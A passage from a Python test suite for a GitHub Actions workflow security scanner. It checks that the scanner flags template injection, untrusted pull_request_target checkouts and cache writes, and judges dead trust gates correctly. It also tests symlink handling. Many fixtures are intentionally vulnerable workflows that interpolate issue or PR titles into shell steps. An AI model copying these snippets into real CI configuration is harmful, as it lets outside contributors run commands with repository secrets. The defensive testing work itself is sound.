    P14.7 into the removed dangerous-triggers check under a different id.
    """
    _write_workflow(tmp_path, "label.yml", (
        "on: pull_request_target\n"
        "jobs:\n"
        "  label:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - uses: actions/labeler@v5\n"
    ))
    assert "P14.7" not in _patterns_for_file(_scan_dir(tmp_path), "label.yml")


def test_p147_silent_when_setup_node_has_no_cache_input(tmp_path: Path) -> None:
    """`actions/setup-node` only writes the shared cache when it is asked to.

    Treating the bare setup action as a cache write would fire P14.7 on most
    `pull_request_target` workflows in existence — the `cache:` input is the
    load-bearing half.
    """
    without = (
        "on: pull_request_target\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - uses: actions/setup-node@v4\n"
        "        with:\n"
        "          node-version: 22\n"
        "      - run: npm ci\n"
    )
    _write_workflow(tmp_path, "build.yml", without)
    assert "P14.7" not in _patterns_for_file(_scan_dir(tmp_path), "build.yml")

    # …and the same workflow WITH `cache:` does fire, so the negative above is
    # about the input, not about the fixture being inert.
    with_cache_root = tmp_path / "with-cache"
    _write_workflow(
        with_cache_root, "build.yml",
        without.replace("          node-version: 22\n",
                        "          node-version: 22\n          cache: npm\n"),
    )
    assert "P14.7" in _patterns_for_file(
        _scan_dir(with_cache_root), "build.yml"
    )


# -----------------------------------------------------------------------------
# Eval substrate: the evals/ fixtures must actually produce what the checks in
# evals/evals.json grade on, or every eval scores against a fiction.
# -----------------------------------------------------------------------------

_EVALS = _SKILL_DIR / "evals" / "fixtures"


def test_eval_inject_fixture_fires_p1410() -> None:
    """`template-injection` and `impostor-check-skipped` both assert a P14.10
    finding on `inject/ci.yml`."""
    patterns = _patterns_for_file(_scan_dir(_EVALS / "inject"), "ci.yml")
    assert "P14.10" in patterns, (
        "the inject eval fixture no longer produces the finding the "
        "template-injection and impostor-check-skipped cases are graded on; "
        f"it produced {sorted(patterns)}"
    )


def test_eval_clean_fixture_is_actually_clean() -> None:
    """`clean-repo` grades a zero-findings run; the fixture must have none."""
    data = _scan_dir(_EVALS / "clean")
    assert data["findings"] == [], (
        f"the clean eval fixture now produces findings: "
        f"{[f['pattern'] for f in data['findings']]}"
    )
    assert data["scan_incomplete"] == []


def test_eval_pwn_request_fires_only_on_the_vulnerable_workflow() -> None:
    """`pwn-request` asserts P14.9 on vulnerable.yml and silence on safe.yml."""
    data = _scan_dir(_EVALS / "pwn-request")
    assert "P14.9" in _patterns_for_file(data, "vulnerable.yml")
    assert _patterns_for_file(data, "safe.yml") == set()


def test_eval_many_findings_produces_the_exact_pattern_set() -> None:
    """`many-findings` asserts that 9 of the 10 vectors are hit.

    Asserted as exact set equality, not a floor: a drifted fixture that
    produced six would still satisfy "at least six distinct groups" while the
    case's stated expectation quietly became false.
    """
    patterns = _all_patterns(_scan_dir(_EVALS / "many-findings"))
    assert patterns == {
        "P14.7", "P14.9", "P14.10", "P14.14",
        "P14.15", "P14.18", "P14.19", "P14.24", "P14.25",
    }, sorted(patterns)
    # The tenth vector, P14.11, is network-gated and cannot fire offline.
    assert "P14.11" not in patterns


def test_every_synthesized_evidence_is_labelled_derived() -> None:
    """Census, not spot-check: `evidence_kind` must match reality everywhere.

    `evidence_kind: source` promises the reader that the quoted lines are IN
    the file and they can go and find them. A correlated detector that
    synthesizes a sentence and defaults to `source` — the default a new
    detector inherits by simply not setting `derived` — breaks that promise
    quietly, and only a reader who went looking would ever notice.
    """
    for fixture in ("many-findings", "inject", "pwn-request"):
        root = _EVALS / fixture
        data = _scan_dir(root)
        for f in data["findings"]:
            wf_text = (root / f["workflow_file"]).read_text(encoding="utf-8")
            quoted = [
                re.sub(r"^\s*\d+:\s?", "", ln).replace(" <-- here", "")
                for ln in f["evidence"].splitlines()
            ]
            # Strip the multi-sink annotation the deduper appends.
            quoted = [re.sub(r"\s*<-- here:.*$", "", q).strip() for q in quoted]
            verbatim = all(not q or q in wf_text for q in quoted)
            if f["evidence_kind"] == "source":
                assert verbatim, (
                    f"{fixture}/{f['workflow_file']} finding {f['id']} claims "
                    f"evidence_kind=source but its evidence is not in the "
                    f"file: {f['evidence']!r}"
                )
            else:
                assert f["evidence_kind"] == "derived", f["evidence_kind"]


def test_unparseable_workflow_is_reported_once_not_once_per_detector(
    tmp_path: Path,
) -> None:
    """Every detector re-parses each workflow, so one broken file printed the
    same multi-line PyYAML error seven to nine times and buried the rest of
    stderr. It is still reported — once — and still a coverage gap."""
    _write_workflow(tmp_path, "broken.yml", "on: push\njobs: [\n  - uses: x\n")
    result = subprocess.run(
        [sys.executable, str(_SCAN_SCRIPT), "--root", str(tmp_path),
         "--gh-impostor", "off"],
        capture_output=True, text=True, check=True,
    )
    n = result.stderr.count("YAML parse error in")
    assert n == 1, f"the parse failure was reported {n} times:\n{result.stderr}"
    data = json.loads(result.stdout)
    assert any(g["workflow_file"].endswith("broken.yml")
               for g in data["scan_incomplete"])


# ---------------------------------------------------------------------------
# Round-2 corpus QA regressions, each named for the repo that exposed it.
# ---------------------------------------------------------------------------


def test_calcom_job_line_is_the_job_key_not_the_blank_line_above_it(
    tmp_path: Path,
) -> None:
    """cal.com's `pr.yml`: `_job_line_in_text` used `^\\s+` under re.MULTILINE,
    and `\\s` matches a newline — so the match could START on the BLANK line
    separating two jobs and run through the line break into the next job's
    indentation. The reported line then landed inside the PRECEDING job's
    block, and a finding cited `jobs.trust-check` while its own evidence named
    `jobs.prepare`."""
    text = (
        "jobs:\n"
        "  prepare:\n"
        "    runs-on: ubuntu-latest\n"
        "\n"
        "  trust-check:\n"
        "    runs-on: ubuntu-latest\n"
    )
    lines = text.splitlines()
    for job, expected in (("prepare", 2), ("trust-check", 5)):
        got = scan._job_line_in_text(text, job)
        assert got == expected, (job, got)
        assert lines[got - 1].strip().startswith(job), lines[got - 1]


def test_calcom_head_ref_or_fallback_is_still_a_template_injection(
    tmp_path: Path,
) -> None:
    """cal.com's `production-build-without-database.yml:72` interpolates
    `${{ github.head_ref || github.ref_name }}` into a `run:` block holding
    roughly a dozen secrets. `||` returns its FIRST operand when truthy, so on
    a pull request the attacker-chosen branch name is exactly what reaches the
    shell — the fallback sanitizes nothing, and the finding was missed."""
    _write_workflow(tmp_path, "prod.yml", (
        "on: pull_request_target\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - run: echo ${{ github.head_ref || github.ref_name }}\n"
    ))
    catalog = scan.load_catalog(_SKILL_DIR / "references" / "security-patterns.md")
    data = scan.scan(catalog, tmp_path, gh_impostor="off")
    assert "P14.10" in _patterns_for_file(data, "prod.yml")


def test_a_safe_shaped_fallback_never_launders_a_text_shaped_primary() -> None:
    """The first operand decides. A `|| ''` on a PR title is still a title."""
    assert not scan._is_shape_safe_expression(
        "${{ github.event.pull_request.title || '' }}")
    assert not scan._is_shape_safe_expression(
        "${{ github.head_ref || github.ref_name }}")
    # …and a genuinely safe primary stays safe whatever the fallback is.
    assert scan._is_shape_safe_expression(
        "${{ github.event.pull_request.number || 0 }}")


def test_grafana_pull_request_commits_is_an_integer_not_an_injection_sink(
) -> None:
    """grafana's `trufflehog.yml:27` writes
    `$(( ${{ github.event.pull_request.commits }} + 2 ))` — shell ARITHMETIC on
    the value, which only parses because GitHub fills it in as an integer. It
    rendered HIGH, the same shape class as `.number`."""
    assert scan._is_shape_safe_expression(
        "${{ github.event.pull_request.commits }}")


def test_react_author_association_is_a_closed_enum_not_attacker_text() -> None:
    """facebook/react had four findings on `author_association`, a
    GitHub-generated closed enum (OWNER … NONE). No member carries a shell
    metacharacter and no outsider can add one. This REVERSES a class the
    catalog previously declared in scope."""
    for ctx in ("issue", "comment", "pull_request"):
        assert scan._is_shape_safe_expression(
            "${{ github.event." + ctx + ".author_association }}"), ctx


def test_inert_gate_is_named_as_inert(tmp_path: Path) -> None:
    """The Snowflake bug (Wiz, Jun 2026) reduced to its single live term.

    `snowflakedb/snowflake-connector-net`'s `jira_issue.yml` gated on
    `github.event.pull_request.user.login != '...'` under `issues` /
    `issue_comment`, neither of which populates a `pull_request`, so the
    comparison was `null != '...'` — always true, and the gate admitted every
    GitHub user.

    The gate in the real file is that term OR'd with another, so the scanner
    declines a whole-gate verdict there and only names the dead field; that
    disjunction is covered by
    `test_compound_gate_with_one_dead_term_keeps_the_verify_wording`. This
    fixture is the bare comparison, which is the shape a verdict IS offered
    for: the generic "verify it" wording is wrong here, because there is no
    remainder to verify.
    """
    _write_workflow(tmp_path, "jira_issue.yml", (
        "on:\n"
        "  issues:\n"
        "    types: [opened]\n"
        "  issue_comment:\n"
        "    types: [created]\n"
        "jobs:\n"
        "  create-issue:\n"
        "    runs-on: ubuntu-latest\n"
        "    if: github.event.pull_request.user.login != 'dependabot[bot]'\n"
        "    steps:\n"
        "      - run: echo '${{ github.event.issue.title }}'\n"
    ))
    data = _scan_dir(tmp_path)
    hits = [f for f in data["findings"] if f["pattern"] == "P14.10"]
    assert hits, "expected the P14.10 injection finding"
    evidence = hits[0]["evidence"] + str(hits[0].get("derived_note") or "")
    assert "github.event.pull_request" in evidence, (
        f"the gate is missing from the evidence entirely: {evidence!r}"
    )
    assert "inert" in evidence.lower(), (
        f"the gate is inert but the evidence does not say so: {evidence!r}"
    )


def test_live_gate_is_not_called_inert(tmp_path: Path) -> None:
    """The same gate under a trigger that DOES populate the object is a real
    control — it keeps the "verify it" wording and must never read as inert."""
    _write_workflow(tmp_path, "pr.yml", (
        "on:\n"
        "  pull_request_target:\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    if: github.event.pull_request.user.login != 'dependabot[bot]'\n"
        "    steps:\n"
        "      - run: echo '${{ github.event.pull_request.title }}'\n"
    ))
    data = _scan_dir(tmp_path)
    hits = [f for f in data["findings"] if f["pattern"] == "P14.10"]
    assert hits, "expected the P14.10 injection finding"
    assert "inert" not in (
        hits[0]["evidence"] + str(hits[0].get("derived_note") or "")
    ).lower(), (
        f"a live gate was reported as inert: {hits[0]['evidence']!r}"
    )


def test_gate_live_under_any_one_declared_trigger_is_not_inert(
    tmp_path: Path,
) -> None:
    """A workflow on several triggers references an object only ONE of them
    populates. That gate is live whenever that trigger fires, so the rule is
    "no declared trigger populates it" — not "this trigger doesn't"."""
    _write_workflow(tmp_path, "mixed.yml", (
        "on:\n"
        "  issues:\n"
        "  pull_request_target:\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    if: github.event.pull_request.user.login != 'dependabot[bot]'\n"
        "    steps:\n"
        "      - run: echo '${{ github.event.issue.title }}'\n"
    ))
    data = _scan_dir(tmp_path)
    hits = [f for f in data["findings"] if f["pattern"] == "P14.10"]
    assert hits, "expected the P14.10 injection finding"
    assert "inert" not in (
        hits[0]["evidence"] + str(hits[0].get("derived_note") or "")
    ).lower(), (
        f"a gate live under one declared trigger was called inert: "
        f"{hits[0]['evidence']!r}"
    )


def test_unknown_trigger_never_yields_an_inert_verdict(tmp_path: Path) -> None:
    """`workflow_call` carries the CALLER's event payload, which this file
    cannot see. Unknown payload → no verdict, never a guess."""
    _write_workflow(tmp_path, "reusable.yml", (
        "on:\n"
        "  workflow_call:\n"
        "  issues:\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    if: github.event.pull_request.user.login != 'dependabot[bot]'\n"
        "    steps:\n"
        "      - run: echo '${{ github.event.issue.title }}'\n"
    ))
    data = _scan_dir(tmp_path)
    hits = [f for f in data["findings"] if f["pattern"] == "P14.10"]
    assert hits, "expected the P14.10 injection finding"
    assert "inert" not in (
        hits[0]["evidence"] + str(hits[0].get("derived_note") or "")
    ).lower(), (
        f"an unknowable payload produced an inert verdict: "
        f"{hits[0]['evidence']!r}"
    )


def _p14_10_evidence(tmp_path: Path, name: str, body: str) -> str:
    _write_workflow(tmp_path, name, body)
    data = _scan_dir(tmp_path)
    hits = [f for f in data["findings"] if f["pattern"] == "P14.10"]
    assert hits, "expected the P14.10 injection finding"
    # The verbatim excerpt and the scanner's gate verdict are separate fields
    # (see RawHit.derived_note); a caller asking "what does this finding tell
    # the reader" wants both.
    return hits[0]["evidence"] + "\n" + str(hits[0].get("derived_note") or "")


def test_equality_gate_against_an_empty_value_never_reads_as_wide_open(
    tmp_path: Path,
) -> None:
    """`==` flips the verdict. `null != 'bot'` is always TRUE and admits
    everyone; `null == 'bot'` is always FALSE and admits nobody. Both are
    broken gates, but reporting the second as "does not restrict who reaches
    this job" tells the reader the exact opposite of what the gate does."""
    evidence = _p14_10_evidence(tmp_path, "eq.yml", (
        "on:\n"
        "  issues:\n"
        "    types: [opened]\n"
        "jobs:\n"
        "  create-issue:\n"
        "    runs-on: ubuntu-latest\n"
        "    if: github.event.pull_request.user.login == 'dependabot[bot]'\n"
        "    steps:\n"
        "      - run: echo '${{ github.event.issue.title }}'\n"
    ))
    assert "does not restrict who reaches this job" not in evidence, (
        f"an always-false gate was described as admitting everyone: "
        f"{evidence!r}"
    )
    assert "never runs" in evidence, (
        f"an always-false gate should say the job never runs: {evidence!r}"
    )


def test_compound_gate_with_one_dead_term_keeps_the_verify_wording(
    tmp_path: Path,
) -> None:
    """The dead term is only one conjunct. The gate as a whole still restricts
    who reaches the job — via the live term — so no INERT verdict is available,
    only the lookup fact plus the ordinary "verify it"."""
    evidence = _p14_10_evidence(tmp_path, "compound.yml", (
        "on:\n"
        "  issues:\n"
        "    types: [opened]\n"
        "jobs:\n"
        "  create-issue:\n"
        "    runs-on: ubuntu-latest\n"
        "    if: >-\n"
        "      github.event.pull_request.user.login != 'dependabot[bot]'\n"
        "      && github.event.issue.user.login == 'trusted-owner'\n"
        "    steps:\n"
        "      - run: echo '${{ github.event.issue.title }}'\n"
    ))
    assert "does not restrict who reaches this job" not in evidence, (
        f"a compound gate with a live term was called wide open: {evidence!r}"
    )
    assert "verify it" in evidence, (
        f"an undecidable gate must keep the verify wording: {evidence!r}"
    )
    assert "no trigger this workflow declares" in evidence, (
        f"the dead term is still worth naming: {evidence!r}"
    )


def test_a_dead_term_in_a_compound_gate_is_not_called_harmless(
    tmp_path: Path,
) -> None:
    """Declining a whole-gate verdict must not become a claim that the dead
    term does nothing.

    A dead term is a CONSTANT, and a constant is the opposite of harmless in a
    compound: `A && (null == 'bot')` is always false, so that comparison closes
    the entire gate on its own, and `A || (null != 'bot')` is always true, so it
    opens the gate no matter what `A` says. Telling the reader the comparison
    "cannot restrict anything" is exactly backwards in the first case and
    understates the second.
    """
    for name, operator, joiner in (
        ("and_eq.yml", "==", "&&"),
        ("or_ne.yml", "!=", "||"),
    ):
        evidence = _p14_10_evidence(tmp_path, name, (
            "on:\n"
            "  issues:\n"
            "    types: [opened]\n"
            "jobs:\n"
            "  create-issue:\n"
            "    runs-on: ubuntu-latest\n"
            "    if: >-\n"
            "      github.event.issue.user.login == 'trusted-owner'\n"
            f"      {joiner} github.event.pull_request.user.login "
            f"{operator} 'dependabot[bot]'\n"
            "    steps:\n"
            "      - run: echo '${{ github.event.issue.title }}'\n"
        ))
        assert "cannot restrict anything" not in evidence, (
            f"{name}: a constant term that can decide the whole gate was "
            f"described as unable to restrict anything: {evidence!r}"
        )
        assert "no trigger this workflow declares" in evidence, (
            f"{name}: the dead term is still worth naming: {evidence!r}"
        )
        assert "verify it" in evidence, (
            f"{name}: an undecidable gate must keep the verify wording: "
            f"{evidence!r}"
        )


def _p14_10_hit(tmp_path: Path, name: str, body: str) -> dict:
    _write_workflow(tmp_path, name, body)
    data = _scan_dir(tmp_path)
    hits = [f for f in data["findings"] if f["pattern"] == "P14.10"]
    assert hits, "expected the P14.10 injection finding"
    return hits[0]


_SNOWFLAKE_JOB = (
    "jobs:\n"
    "  create-issue:\n"
    "    runs-on: ubuntu-latest\n"
    "    if: github.event.pull_request.user.login != 'dependabot[bot]'\n"
    "    steps:\n"
    "      - run: echo '${{ github.event.issue.title }}'\n"
)


def test_the_gate_verdict_is_not_dressed_as_quoted_source(
    tmp_path: Path,
) -> None:
    """P14.10's evidence is a verbatim excerpt, rendered by report.py inside a
    ```yaml fence with a line-number gutter. A sentence the scanner assembled
    does not belong in there — `RawHit.derived_note` is the channel built for
    "this quoted line, because of a condition elsewhere in the job"."""
    hit = _p14_10_hit(
        tmp_path, "jira_issue.yml",
        "on:\n  issues:\n    types: [opened]\n" + _SNOWFLAKE_JOB,
    )
    for line in hit["evidence"].splitlines():
        assert re.match(r"\s*\d+:(?: |$)", line), (
            f"non-source line inside verbatim evidence: {line!r}"
        )
    assert "inert" in (hit.get("derived_note") or "").lower(), (
        f"the gate verdict is missing from derived_note: {hit!r}"
    )


def test_a_live_gate_puts_no_bypass_sentence_on_an_injection_finding(
    tmp_path: Path,
) -> None:
    """"The finding stands only if that gate can be bypassed" is true of the
    correlated chains, whose payoff leg IS the untrusted trigger. It is false
    of an injection: the catalog says occurrences on trusted triggers "still
    execute attacker-influenced text as shell and are mechanical to fix". On
    P14.10 the note is carried only when the gate is provably dead."""
    hit = _p14_10_hit(
        tmp_path, "pr.yml",
        "on:\n  pull_request_target:\njobs:\n  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    if: github.event.pull_request.user.login != 'dependabot[bot]'\n"
        "    steps:\n"
        "      - run: echo '${{ github.event.pull_request.title }}'\n",
    )
    assert not (hit.get("derived_note") or ""), (
        f"a live gate produced a bypass sentence: {hit!r}"
    )
    assert "gate condition" not in hit["evidence"], (
        f"the gate sentence leaked into the verbatim evidence: {hit!r}"
    )


def test_a_step_level_gate_withdraws_the_job_level_verdict(
    tmp_path: Path,
) -> None:
    """The finding is a STEP; the gate we judge is the JOB's. When the step
    carries its own `if:`, "the gate does not restrict who reaches this job"
    is true of the job and misleading about the finding — the step's own
    guard is the live control and this code never looked at it."""
    hit = _p14_10_hit(
        tmp_path, "stepgate.yml",
        "on:\n  issues:\n    types: [opened]\n"
        "jobs:\n  create-issue:\n"
        "    runs-on: ubuntu-latest\n"
        "    if: github.event.pull_request.user.login != 'dependabot[bot]'\n"
        "    steps:\n"
        "      - if: github.event.issue.user.login == 'trusted-owner'\n"
        "        run: echo '${{ github.event.issue.title }}'\n",
    )
    assert not (hit.get("derived_note") or ""), (
        f"a step with its own gate still got the job-level verdict: {hit!r}"
    )
    assert "gate condition" not in hit["evidence"], (
        f"a step with its own gate still got the job-level verdict: {hit!r}"
    )


def test_deployment_events_do_populate_workflow_run() -> None:
    """`deployment` and `deployment_status` payloads carry top-level
    `workflow_run` (and `workflow`) whenever the deployment came from a
    workflow, which is the normal case. Calling such a gate dead is the
    "your working gate is useless" failure this check exists to avoid."""
    for trigger in ("deployment", "deployment_status"):
        note = scan._gate_note(
            {"if": "github.event.workflow_run.conclusion == 'success'"},
            [trigger],
        )
        assert "inert" not in note.lower(), (trigger, note)
        assert "never runs" not in note.lower(), (trigger, note)


def test_a_literal_that_casts_to_zero_declines_the_verdict() -> None:
    """GitHub casts mismatched types to a number, so an absent value (0)
    compares EQUAL to '0' just as it does to ''. Every zero-valued literal
    inverts the operator table, so no verdict is offered for one."""
    note = scan._gate_note(
        {"if": "github.event.pull_request.number == '0'"}, ["issues"],
    )
    assert "never runs" not in note.lower(), note
    assert "always false" not in note.lower(), note
    assert "no trigger this workflow declares" in note, note
    # And it must not invent a remainder: `== '0'` IS the whole condition.
    assert "the rest of the condition decides" not in note, note
    assert "which is not evaluated here — verify it" in note, note


def test_ubiquitous_event_fields_are_never_judged_inert(tmp_path: Path) -> None:
    """`github.event.sender` rides on every webhook payload but appears in no
    trigger's table entry, so only the `_GATE_CHECKED_OBJECTS` intersection
    keeps it from reading as absent. Without it, an ordinary workflow is told
    its gate does nothing."""
    hit = _p14_10_hit(
        tmp_path, "sender.yml",
        "on:\n  pull_request_target:\n"
        "jobs:\n  build:\n    runs-on: ubuntu-latest\n"
        "    if: github.event.sender.login != 'dependabot[bot]'\n"
        "    steps:\n"
        "      - run: echo '${{ github.event.pull_request.title }}'\n",
    )
    assert not (hit.get("derived_note") or ""), (
        f"a field present in every payload was judged inert: {hit!r}"
    )


def test_a_workflow_with_no_parseable_triggers_yields_no_verdict(
    tmp_path: Path,
) -> None:
    """Zero KNOWN triggers is not zero populated objects — it is no
    information. `_on_trigger_names` returns [] for an absent, null or
    unparseable `on:`, and this detector has no `on:` guard of its own."""
    hit = _p14_10_hit(
        tmp_path, "noon.yml",
        "name: fragment\n"
        "jobs:\n  build:\n    runs-on: ubuntu-latest\n"
        "    if: github.event.pull_request.user.login != 'dependabot[bot]'\n"
        "    steps:\n      - run: echo '${{ github.event.issue.title }}'\n",
    )
    assert not (hit.get("derived_note") or ""), (
        f"an unknown trigger set produced a verdict: {hit!r}"
    )


def test_a_schedule_only_workflow_can_reach_an_inert_verdict() -> None:
    """`schedule` is the one table entry mapping to the empty set, and the
    trigger most likely to PRODUCE a verdict: a cron run populates no event
    object at all, so every trust gate built on one is dead."""
    note = scan._gate_note(
        {"if": "github.event.pull_request.user.login != 'dependabot[bot]'"},
        ["schedule"],
    )
    assert "INERT" in note, note
    assert "does not restrict who reaches this job" in note, note


def test_two_dead_objects_read_as_a_plural_sentence() -> None:
    """The sentence is the reader-facing product of the whole check; naming
    two objects and then saying "that comparison is" reads as a bug."""
    note = scan._gate_note(
        {"if": "github.event.pull_request.number > 0 || github.event.release.tag_name != ''"},
        ["issues"],
    )
    assert "`github.event.pull_request`" in note, note
    assert "`github.event.release`" in note, note
    assert "those comparisons are against an empty value" in note, note
    assert "that comparison is" not in note, note


def test_the_gate_note_trigger_list_stays_a_required_argument() -> None:
    """`triggers` is a required parameter precisely so a call site that
    forgets it is a TypeError rather than a check that silently stops
    reporting. Pin the signature so nobody restores the default."""
    import inspect

    params = inspect.signature(scan._gate_note).parameters
    assert params["triggers"].default is inspect.Parameter.empty, (
        "triggers must stay required — a defaulted trigger list turns a "
        "missed call site into permanent silence on a security verdict"
    )


def test_the_untrusted_checkout_chain_also_names_an_inert_gate(
    tmp_path: Path,
) -> None:
    """P14.9's correlation site takes the same gate note. Nothing pinned that
    it could fire at all — reverting that call site to the one-argument form
    left the whole suite green."""
    _write_workflow(tmp_path, "pwn.yml", (
        "on: pull_request_target\n"
        "jobs:\n"
        "  bench:\n"
        "    runs-on: ubuntu-latest\n"
        "    if: github.event.issue.user.login != 'dependabot[bot]'\n"
        "    steps:\n"
        "      - uses: actions/checkout@v4\n"
        "        with:\n"
        "          ref: ${{ github.event.pull_request.head.sha }}\n"
        "      - run: make bench\n"
    ))
    data = _scan_dir(tmp_path)
    hits = [f for f in data["findings"] if f["pattern"] == "P14.9"]
    assert hits, "expected the P14.9 untrusted-checkout chain finding"
    assert "INERT" in hits[0]["evidence"], hits[0]["evidence"]


def test_a_dead_term_in_a_disjunction_claims_no_remainder() -> None:
    """The neutral wording used to say "the rest of the condition decides who
    reaches this job". That assumes AND. Under OR the dead term can decide the
    whole gate by itself — snowflakedb's real gate is a disjunction, and there
    "verify the remainder" points the reader away from the live problem. There
    is no evaluator here, so the honest note claims nothing about the rest."""
    real = (
        "((github.event_name == 'issue_comment' && "
        "github.event.comment.user.login == 'sfc-gh-mkeller') || "
        "(github.event_name == 'issues' && "
        "github.event.pull_request.user.login != 'wss[bot]'))"
    )
    note = scan._gate_note({"if": real}, ["issues", "issue_comment"])
    assert "the rest of the condition decides" not in note, note
    assert "stands only if that remainder can be bypassed" not in note, note
    assert "no trigger this workflow declares" in note, note


def test_a_lone_declined_comparison_claims_no_remainder() -> None:
    """`!= 0` is unquoted and `!(...)` is a negation, so neither settles a
    direction — but both ARE the whole condition. Saying "the rest of the
    condition decides" invents a remainder that does not exist."""
    for cond in (
        "github.event.pull_request.number != 0",
        "!(github.event.pull_request.user.login == 'bot')",
        "github.event.pull_request.number == '0'",
    ):
        note = scan._gate_note({"if": cond}, ["issues"])
        assert "the rest of the condition decides" not in note, (cond, note)


def test_an_object_named_inside_a_string_literal_is_not_read_by_the_gate(
) -> None:
    """`_GATE_EVENT_REF_RE` scans the raw condition text, so a `github.event.`
    mention inside a quoted string counted as an object the gate reads. That
    turned a perfectly live gate into a dead-field report."""
    note = scan._gate_note(
        {"if": "github.event.pull_request.user.login != "
               "'filed by github.event.discussion bot'"},
        ["pull_request_target"],
    )
    # The note quotes the condition verbatim, so the literal's text appears;
    # what must NOT appear is the claim that the gate READS that object.
    assert "`github.event.discussion`" not in note, note
    assert "no trigger this workflow declares" not in note, note
    assert "verify it" in note, note


def test_only_a_legal_json_number_worth_zero_declines_the_verdict() -> None:
    """GitHub parses a string "from any legal JSON number format, otherwise
    NaN". `'+0'` and `' 0 '` are not legal JSON numbers, so GitHub reads NaN,
    the comparison is not equal to an absent value, and a verdict IS
    available. Python's `float()` accepts all three, so using it as the parser
    threw those verdicts away."""
    for literal in ("+0", " 0 "):
        note = scan._gate_note(
            {"if": f"github.event.pull_request.number != '{literal}'"},
            ["issues"],
        )
        assert "INERT" in note, (literal, note)
    for literal in ("0", "0.0", "-0", "0e5", ""):
        note = scan._gate_note(
            {"if": f"github.event.pull_request.number != '{literal}'"},
            ["issues"],
        )
        assert "INERT" not in note, (literal, note)


def test_evidence_gutter_check_tolerates_a_blank_source_line(
    tmp_path: Path,
) -> None:
    """A blank line inside the quoted excerpt renders as a bare `NN:`. Any
    assertion about evidence shape has to allow it, or it only passes on
    fixtures that happen to have no blank lines."""
    hit = _p14_10_hit(
        tmp_path, "blank.yml",
        "on:\n  issues:\n    types: [opened]\n"
        "jobs:\n  create-issue:\n    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - name: file\n"
        "        run: echo '${{ github.event.issue.title }}'\n"
        "\n"
        "      - run: true\n",
    )
    for line in hit["evidence"].splitlines():
        assert re.match(r"\s*\d+:(?: |$)", line), (
            f"non-source line inside verbatim evidence: {line!r}"
        )


# -----------------------------------------------------------------------------
# symlinked workflow entries (issue #37)
# -----------------------------------------------------------------------------


def test_symlinked_workflow_escaping_the_directory_is_skipped_not_followed(
    tmp_path: Path,
) -> None:
    """A `.github/workflows/*.yml` entry that is a symlink pointing outside
    `.github/workflows/` must never be read: following it would surface the
    target file's path and contents in evidence or coverage output,
    disclosing filesystem content the scan was never scoped to touch."""
    secret = tmp_path.parent / "outside-secret.yml"
    secret.write_text("on: push\njobs:\n  b:\n    runs-on: x\n", encoding="utf-8")
    _write_workflow(
        tmp_path, "legit.yml",
        "on: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n"
        "    steps:\n      - run: echo hi\n",
    )
    wf_dir = tmp_path / ".github" / "workflows"
    (wf_dir / "evil.yml").symlink_to(secret)

    data = _scan_dir(tmp_path)

    assert data["scanned_workflows"] == 1, "the escaping symlink was followed"
    assert not any(
        f.get("workflow_file", "").endswith("evil.yml") for f in data["findings"]
    ), "the escaping symlink produced findings — it was read"
    notes = data["scan_incomplete"]
    assert any(n["workflow_file"].endswith("evil.yml") for n in notes), (
        "the skipped symlink must be named in scan_incomplete"
    )
    assert not any("outside-secret" in n["reason"] for n in notes), (
        "the coverage note must name the symlink, not disclose its target"
    )


def test_skipped_workflow_symlink_makes_workflow_wide_facts_unmeasured(
    tmp_path: Path,
) -> None:
    """A workflow symlink discovery refuses to follow was never read, so it is
    a whole-file gap: it must reach `scan_incomplete`, which is what turns the
    every-workflow config facts to `unmeasured`. Listed only as a coverage
    note, the sibling alone would answer "every workflow declares
    permissions" for a file nobody read."""
    wf = ("on: push\npermissions:\n  contents: read\njobs:\n  b:\n"
          "    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n")
    _write_workflow(tmp_path, "legit.yml", wf)
    elsewhere = tmp_path / "docs"
    elsewhere.mkdir()
    (elsewhere / "target.yml").write_text(wf, encoding="utf-8")
    (tmp_path / ".github" / "workflows" / "evil.yml").symlink_to(
        elsewhere / "target.yml")

    data = _scan_dir(tmp_path)

    gaps = data["scan_incomplete"]
    assert [g["workflow_file"] for g in gaps] == [".github/workflows/evil.yml"]
    assert "docs" not in gaps[0]["reason"], "the gap must not disclose the target"
    unmeasured = [f for f in data["security_score"]["facts"]
                  if f["outcome"] == "unmeasured"
                  and "evil.yml" in f.get("evidence", "")]
    assert unmeasured, "workflow-wide facts passed over a file nobody read"


def test_symlinked_workflows_directory_with_no_legit_files_is_refused(
    tmp_path: Path,
) -> None:
    """`.github/workflows/` itself can be a symlink to an external directory.
    `glob.glob` follows that transparently, so every match it returns is
    already a dereferenced REGULAR file — none of them test True for
    `.is_symlink()`. A containment check gated on the glob hit itself being a
    symlink would miss this entirely and let every file in the external
    directory be read and reported as if it were an ordinary in-repo
    workflow — the check has to apply to every match's fully resolved path,
    not just to matches that are themselves symlinks.

    Every file this repo's `.github/workflows/` resolves to lives outside it,
    so nothing is left to scan once the escape is caught — same shape as an
    empty or missing workflows directory, which the scanner already refuses
    rather than reporting a vacuous clean pass
    (`test_zero_workflows_is_refused_not_reported_clean`). The refusal
    message must still not name the external directory it refused to read.

    Exit code and empty stdout alone do not pin this: unfixed code raises an
    uncaught `ValueError` for this exact fixture (a resolved path escaping
    `root` reaches `f.relative_to(root)` unguarded), which also exits 1 with
    empty stdout. The stderr text has to name the actual refusal — "no
    workflow files found" — or this test cannot tell the intended
    `CoverageError` apart from that crash.
    """
    outside = tmp_path.parent / (tmp_path.name + "-outside-workflows")
    outside.mkdir()
    (outside / "evil.yml").write_text(
        "on:\n  issues:\n    types: [opened]\n"
        "jobs:\n  b:\n    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - run: echo '${{ github.event.issue.title }}'\n",
        encoding="utf-8",
    )
    (tmp_path / ".github").mkdir()
    (tmp_path / ".github" / "workflows").symlink_to(outside)

    result = subprocess.run(
        [sys.executable, str(_SCAN_SCRIPT), "--root", str(tmp_path),
